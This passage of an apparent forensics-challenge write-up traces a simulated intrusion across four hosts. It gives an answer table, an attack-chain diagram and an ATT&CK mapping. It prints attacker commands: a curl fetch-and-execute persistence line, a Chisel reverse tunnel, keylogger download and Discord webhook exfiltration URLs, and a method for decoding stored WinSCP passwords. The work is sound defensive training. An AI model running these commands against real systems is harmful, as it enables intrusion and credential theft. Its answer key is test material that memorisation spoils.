Password: A35C4358B2E944E32F6D2E24656F726D6E6D726A64726E6D650F6D2E24032A2612180C6B65252A3CF84478EBB94F4E63E009
```

![](/images/posts/corpdown-2/pic51.png)

Obviously `Password` isn't stored in plaintext. Looking at WinSCP's official password encryption routine in [Security.cpp](https://github.com/winscp/winscp/blob/00508ccba8b01b06e9c8c57e2953f5d3011d0607/source/core/Security.cpp), the encoding works like this:

```cpp
plaintext = UTF8(username + hostname + password)
encoded_byte = (~plaintext_byte) XOR 0xA3
```

There's a handy tool called [winscppasswd](https://github.com/anoopengineer/winscppasswd) that splits the hex string into nibbles and decodes each byte using that exact formula:

```bash
./winscppasswd.exe 93.121.68.219 s1rx A35C4358B2E944E32F6D2E24656F726D6E6D726A64726E6D650F6D2E24032A2612180C6B65252A3CF84478EBB94F4E63E009
```

![](/images/posts/corpdown-2/pic52.png)

So the answer is: `s1rx:S1rx_vzNDP79yv`

## 3. Questions and Answers

<table style="width: 100%; border-collapse: collapse; color: #ffffff; background-color: #1e1e1e; font-family: sans-serif;">
  <thead>
    <tr style="background-color: #333333;">
      <th width="5%" style="border: 1px solid #444444; padding: 10px; text-align: center; width: 5%;">Task</th>
      <th width="55%" style="border: 1px solid #444444; padding: 10px; text-align: center; width: 55%;">Question</th>
      <th width="40%" style="border: 1px solid #444444; padding: 10px; text-align: center; width: 40%;">Answer</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">1</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor abused an internal communication service between employees and shared a malicious file to facilitate lateral movement within the network. This activity is believed to have originated from TriDsk-WKS02 which was recently compromised. Provide the full path of the file that was downloaded.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>C:\Users\<wbr>Martha\<wbr>Downloads\<wbr>TriDsk-OCT-2025_<wbr>ReleaseNotes_<wbr>v1.pdf.lnk</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">2</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor downloaded a keylogger to the endpoint to capture user keystrokes. Provide the exact URL used to download the keylogger.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>http://<wbr>93.121.68.219:8908/<wbr>645.exe</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">3</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor identified and abused a protocol that enabled pivoting to other endpoint within the environment. They used a tool to facilitate further lateral movement abusing this protocol. Find the full command line used to move laterally using port forwarding.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>powershell -Command C:\Users\<wbr>martha\<wbr>AppData\<wbr>Local\<wbr>Temp\<wbr>svchosts.exe client --fingerprint YyOMHvo9v7CraOiZmWDmEuRvP6fiIsIeroYRZUqq7f0= 93.121.68.219:8080 R:8000:10.101.1.12:22</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">4</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">To force the user to re-enter their credentials for credential harvesting, the threat actor deployed a script that continuously monitors for the execution of the process related to the protocol being abused and immediately terminates it. Provide the process termination time.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>2025-12-26 00:52:51</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">5</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Identify the time interval (in milliseconds) that the keylogger waits before sending captured data to the server.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>1200000</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">6</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The keylogger exfiltrated captured data to a remote server. Provide the full destination URL.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>https://<wbr>discord.com/<wbr>api/<wbr>webhooks/<wbr>1452445434894221455/<wbr>pKIO5TZGrGL7KaWLb_<wbr>H03S61nI9OcRe_<wbr>UKvEHhOBgG507IyprUxzYzBSOyTj46c2AVCY</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">7</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">After harvesting credentials, the threat actor moved laterally to another endpoint. When did they successfully authenticate to the new endpoint?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>2025-12-26 01:33:03</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">8</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">After moving laterally to the second system, the threat actor downloaded two malicious executables. When was the second executable file downloaded?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>2025-12-26 01:50:20</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">9</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor established persistence on this newly compromised endpoint after successfully escalating privileges. What is the full command that is executed as part of the persistence mechanism?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>curl -fsSL http://<wbr>93.121.68.219:8908/<wbr>updat3 -o /dev/<wbr>shm/<wbr>.upd &amp;&amp; chmod +x /dev/<wbr>shm/<wbr>.upd &amp;&amp; /dev/<wbr>shm/<wbr>.upd</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">10</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Determine the total dwell time, in minutes, that the threat actor spent on the second endpoint.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>230.42</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">11</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor performed lateral movement from Second Compromised Endpoint to another endpoint. Which alternative user account was used to access the target endpoint?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>FileSrv_Admin</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">12</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor obtained initial access on third machine by downloading and executing a malicious executable. Provide the full command used to execute the malicious file.</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>powershell -c Start-Process C:\Users\<wbr>Administrator\<wbr>Music\<wbr>update.exe</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">13</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What is the full file path associated with the malicious service created on the third compromised endpoint?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>\\<wbr>127.0.0.1\<wbr>ADMIN$\<wbr>f94c290.exe</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">14</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">When was Windows Defender real-time protection disabled on the endpoint?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>2025-12-26 02:48:44</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">15</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor created a new user account and added it to the 'Domain Admins' group. What is the name of the user account?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>s1rx</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">16</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor attempted to enable the RDP protocol on the endpoint but failed in doing so. They then moved laterally to another endpoint and successfully enabled RDP for remote access. When was RDP enabled?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>2025-12-26 04:14:10</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">17</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">After enabling RDP on the fourth endpoint, when did the attacker successfully log in via RDP using the backdoor account?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>2025-12-26 04:23:02</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">18</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">The threat actor identified an application used by the IT team, installed it using the installer file already on the system and abused it for data exfiltration. What is the application name and version?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>WinSCP 6.5.3</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">19</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What was the full file path of the staged data that the threat actor later exfiltrated?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center; overflow-wrap: anywhere; word-break: break-word;"><code>C:\Users\<wbr>Public\<wbr>Downloads\<wbr>Backup.7z</code></td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">20</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">What username and password did the threat actor use to authenticate to the external exfiltration server?</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;"><code>s1rx:S1rx_vzNDP79yv</code></td>
    </tr>
  </tbody>
</table>

## 4. Attack chain
```mermaid
flowchart LR
    classDef initial fill:#d9ead3,stroke:#38761d,color:#000;
    classDef execution fill:#fff2cc,stroke:#bf9000,color:#000;
    classDef credential fill:#fce5cd,stroke:#b45f06,color:#000;
    classDef lateral fill:#cfe2f3,stroke:#3d85c6,color:#000;
    classDef persistence fill:#ead1dc,stroke:#a64d79,color:#000;
    classDef impact fill:#f4cccc,stroke:#cc0000,color:#000;

    subgraph P1["Phase 1 - TriDsk-WKS01 (10.101.2.7)"]
        direction TB
        A["Compromised WKS02<br/>sends malicious LNK<br/>via internal chat"]:::initial
        B["Martha opens malicious<br/>PDF shortcut"]:::execution
        C["LNK downloads & runs<br/>wctBB85.exe (Empire)"]:::execution
        D["Scheduled task 'update'<br/>runs payload every 10 min"]:::persistence
        E["Downloads keylogger<br/>645.exe -> temp.exe"]:::credential
        F["Kills ssh.exe on launch<br/>forcing password re-entry"]:::credential
        G["Exfiltrates keystrokes<br/>to Discord webhook"]:::credential
        H["Chisel reverse tunnel:<br/>remote port 8000<br/>to APP01 SSH port 22"]:::lateral

        A --> B --> C
        C --> D
        C --> E
        C --> F
        E --> G
        C --> H
    end

    subgraph P2["Phase 2 - APP01 (10.101.1.12)"]
        direction TB
        I["SSH login as dev01<br/>at 01:33:03 UTC"]:::lateral
        J["Downloads two<br/>Linux payloads"]:::execution
        J1["First file<br/>/tmp/bash"]:::execution
        J2["Second file<br/>/tmp/sh"]:::execution
        K["Payload executes<br/>with root privileges"]:::execution
        L["Creates masqueraded<br/>systemd service"]:::persistence
        M["Service fetches hidden<br/>payload /dev/shm/.upd"]:::persistence

        I --> J
        J --> J1
        J --> J2
        J1 --> K
        J2 --> K
        K --> L --> M
    end

    subgraph P3["Phase 3 - DC01 (10.101.1.10)"]
        direction TB
        N["APP01 accesses DC01<br/>as FileSrv_Admin"]:::lateral
        N1["NTLM authentication"]:::lateral
        O["Downloads & executes<br/>update.exe"]:::execution
        Q["Disables Defender<br/>at 02:48:44 UTC"]:::execution
        P["Creates service f94c290<br/>at 03:33:44 UTC"]:::execution
        R["Creates s1rx account<br/>added to Domain Admins"]:::persistence

        N --> N1 --> O
        O --> Q --> P --> R
    end

    subgraph P4["Phase 4 - FS01"]
        direction TB
        S["WMI enables RDP<br/>and firewall rules"]:::lateral
        T["RDP login as s1rx<br/>at 04:23:02 UTC"]:::lateral
        U["Installs WinSCP 6.5.3<br/>from IT share"]:::execution
        X["Saves external session<br/>s1rx@93.121.68.219"]:::execution
        Y["Uses 7-Zip to create<br/>Backup.7z"]:::execution
        V["Moves archive to<br/>Public Downloads"]:::impact
        W["Exfiltrates Backup.7z<br/>via WinSCP"]:::impact

        S --> T --> U
        U --> X
        U --> Y
        Y --> V
        X --> W
        V --> W
    end

    P1 -->|SSH via Chisel| P2
    P2 -->|NTLM as FileSrv_Admin| P3
    P3 -->|WMI and RDP| P4
```

## 5. MITRE ATT&CK Mapping
| Tactic | Technique | ID | Evidence from Investigation |
|---|---|:---:|---|
| Lateral Movement | Internal Spearphishing | T1534 | The attacker abused an internal communication service from the compromised WKS02 to send a malicious shortcut to Martha on WKS01. |
| Execution | User Execution: Malicious File | T1204.002 | Martha executed <code>TriDsk-OCT-2025_ReleaseNotes_v1.pdf.lnk</code>, launching the initial payload on WKS01. |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 | PowerShell was used to download and run the keylogger, Chisel, and <code>update.exe</code>, as well as to execute <code>Invoke-ProcessKiller</code>. |
| Persistence | Scheduled Task/Job: Scheduled Task | T1053.005 | A scheduled task named <code>update</code> was configured to run <code>wctBB85.exe</code> every 10 minutes on WKS01. |
| Credential Access | Input Capture: Keylogging | T1056.001 | <code>645.exe</code>/<code>temp.exe</code> logged user keystrokes and saved them to <code>edg698F.dat</code>. |
| Exfiltration | Exfiltration Over Web Service: Exfiltration Over Webhook | T1567.004 | The keylogger exfiltrated captured keystrokes to an attacker-controlled Discord webhook. |
| Command and Control | Proxy: Internal Proxy | T1090.001 | Chisel set up a reverse port-forwarding tunnel through WKS01 to expose APP01's SSH service. |
| Lateral Movement | Remote Services: SSH | T1021.004 | The attacker used the harvested <code>dev01@TriDsk.local</code> credentials to authenticate to APP01 over SSH. |
| Command and Control | Ingress Tool Transfer | T1105 | The attacker downloaded <code>645.exe</code>, <code>b22</code>, <code>b21</code>, <code>updat3</code>, and <code>t.exe</code> from <code>93.121.68.219</code>. |
| Privilege Escalation | Exploitation for Privilege Escalation | T1068 | A downloaded Linux payload achieved root privileges on APP01 before the persistent systemd service was installed. |
| Persistence | Create or Modify System Process: Systemd Service | T1543.002 | <code>systemd-journald-helper.service</code> continuously downloaded and executed the hidden payload <code>/dev/shm/.upd</code>. |
| Defense Evasion | Masquerading: Match Legitimate Name or Location | T1036.005 | Names such as <code>svchosts.exe</code> and <code>systemd-journald-helper.service</code> mimicked legitimate system components. |
| Lateral Movement | Valid Accounts: Domain Accounts | T1078.002 | The attacker used <code>dev01@TriDsk.local</code>, <code>FileSrv_Admin</code>, and <code>s1rx</code> sequentially to move across hosts. |
| Execution | Windows Management Instrumentation | T1047 | Execution traces via WMI show the attacker used this remote management mechanism to enable RDP on FS01. |
| Lateral Movement | Remote Services: SMB/Windows Admin Shares | T1021.002 | The malicious service on DC01 referenced its executable via <code>\\127.0.0.1\ADMIN$\f94c290.exe</code>. |
| Execution | System Services: Service Execution | T1569.002 | The attacker created a temporary service <code>f94c290</code> to run a payload as <code>LocalSystem</code> on DC01. |
| Defense Evasion | Impair Defenses: Disable or Modify Tools | T1562.001 | Windows Defender real-time protection was disabled on DC01. |
| Persistence | Create Account: Domain Account | T1136.002 | The attacker created the domain account <code>s1rx</code>. |
| Persistence / Privilege Escalation | Account Manipulation | T1098 | The attacker added <code>s1rx</code> to the privileged <code>Domain Admins</code> group. |
| Lateral Movement | Remote Services: Remote Desktop Protocol | T1021.001 | RDP was enabled on FS01 and the attacker opened an interactive remote session as <code>s1rx</code>. |
| Exfiltration | Exfiltration Over Alternative Protocol | T1048 | WinSCP transferred the staged archive to the external server <code>93.121.68.219</code> using the saved session <code>s1rx@93.121.68.219</code>. |
